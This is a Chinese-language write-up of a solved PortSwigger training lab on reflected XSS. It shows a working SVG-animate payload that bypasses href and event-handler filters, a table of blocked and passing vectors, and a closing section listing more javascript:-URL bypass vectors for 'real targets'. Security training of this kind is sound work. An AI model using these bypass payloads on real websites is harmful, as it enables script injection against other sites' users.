# XSS-02：SVG 动画绕过「事件处理器 + href」过滤（EXPERT，Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger · Reflected XSS with event handlers and href attributes blocked |
| 实例 | `0ad300d30403fb0280438fd200e20023.web-security-academy.net` |
| 目标 | 注入一个「被点击时执行 alert」的向量 |
| 结果 | **Solved**（发请求后 3 秒内判分） |
| 手法 | `<svg><a><animate attributeName=href values=javascript:alert(1)>` |

## 一、Payload

解码后：

```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>
```

URL：

```
https://<LAB>/?search=%3Csvg%3E%3Ca%3E%3Canimate+attributeName%3Dhref+values%3Djavascript%3Aalert(1)+%2F%3E%3Ctext+x%3D20+y%3D20%3EClick%20me%3C%2Ftext%3E%3C%2Fa%3E
```

反射结果（只保留关键片段）：

```html
<h1>0 search results for '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>'</h1>
```

## 二、过滤矩阵（实测）

| 向量 | 响应 | 结论 |
|---|---|---|
| `<img src=x onerror=alert(1)>` | `Tag is not allowed` | 标签白名单没有 `img`，事件属性根本没机会出现 |
| `<a href=javascript:alert(1)>Click me</a>` | `Attribute is not allowed` | `href` 被属性级黑名单拦 |
| `<svg><a><animate attributeName=href values=javascript:alert(1) /><text …>Click me</text></a>` | 原样反射 | **`animate` 不在过滤范围**，`href` 是运行时被动画写上去的 |

关键点：过滤器检查的是**静态属性名**（`href=`、`on*=`），而 `<animate attributeName=href values=…>` 里的 `href` 只是**字符串值**，不是属性名；等 SVG 动画跑起来，`<a>` 的 `href` 才被赋成 `javascript:alert(1)`，此时已经绕过了服务端检查。

## 三、判分链路

这一关的点睛之笔是题面那句「向量里要出现 `Click`，好让模拟用户去点」：

```
GET /?search=<payload>   （浏览器 UA）
→ 3 秒后首页 is-solved / Congratulations
```

也就是说，平台会用**模拟用户**加载你请求过的 URL 并点击含 “Click” 的向量，`alert` 一弹就判分。我们不需要自己点。

## 四、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | `onerror` 被标签白名单拦 | `?search=<img src=x onerror=alert(1)>` → `Tag is not allowed` |
| E2 | `href` 被属性黑名单拦 | `?search=<a href=javascript:alert(1)>Click me</a>` → `Attribute is not allowed` |
| E3 | SVG 动画向量原样反射 | 响应体含完整 `<svg><a><animate …>` |
| E4 | 判分 | 首页出现 `is-solved` / `Congratulations`（`runs/_data/m10_home.html`） |

## 五、可迁移到真实目标

```
① 先用会被拦的向量确认过滤粒度：
   <img src=x onerror=alert(1)>      → 标签级白名单？
   <a href=javascript:alert(1)>x</a> → 属性级黑名单？
② 找「运行时才生效」的写法，绕过静态检查：
   SVG：  <animate attributeName=href values=javascript:alert(1)>
          <set attributeName=href to=javascript:alert(1)>
          <animate attributeName=onbegin …>（若事件属性未被拦）
   其他： <meta http-equiv=refresh content="0;url=javascript:…">
          <form action=javascript:alert(1)><button>Click</button></form>
          <object data=javascript:…>、<use href=…>
③ 需要交互的目标，向量里必须含可点击文字（本例要求 "Click"），
   并把 payload 挂在「点击后触发」的链路上
④ 先发一次请求看平台是否回放/判分，比先搭浏览器快得多
```

过滤器只覆盖「写出来的属性」，覆盖不了「运行时被改写出来的属性」—— 这是所有基于白名单的 HTML 净化器的共同盲区。

## 六、教训

1. **先摸过滤粒度再写 payload**：`Tag is not allowed` 和 `Attribute is not allowed` 是两句不同的话，分别指向标签白名单和属性黑名单，打法完全不同。
2. **`href` 被拦 ≠ 链接被拦**：`animate attributeName=href` 把 `href` 降级成字符串值，静态检查必然漏。
3. **判分可能依赖模拟用户**：题面要求向量里带 “Click” 不是废话，是判分条件；向量做成不可点等于没做。
4. **这次没搭浏览器**：一次带浏览器 UA 的 GET 就判分了 —— 说明该平台对这种「访问即触发」的 lab 走的是请求回放 + 模拟点击，别一上来就折腾 CDP。
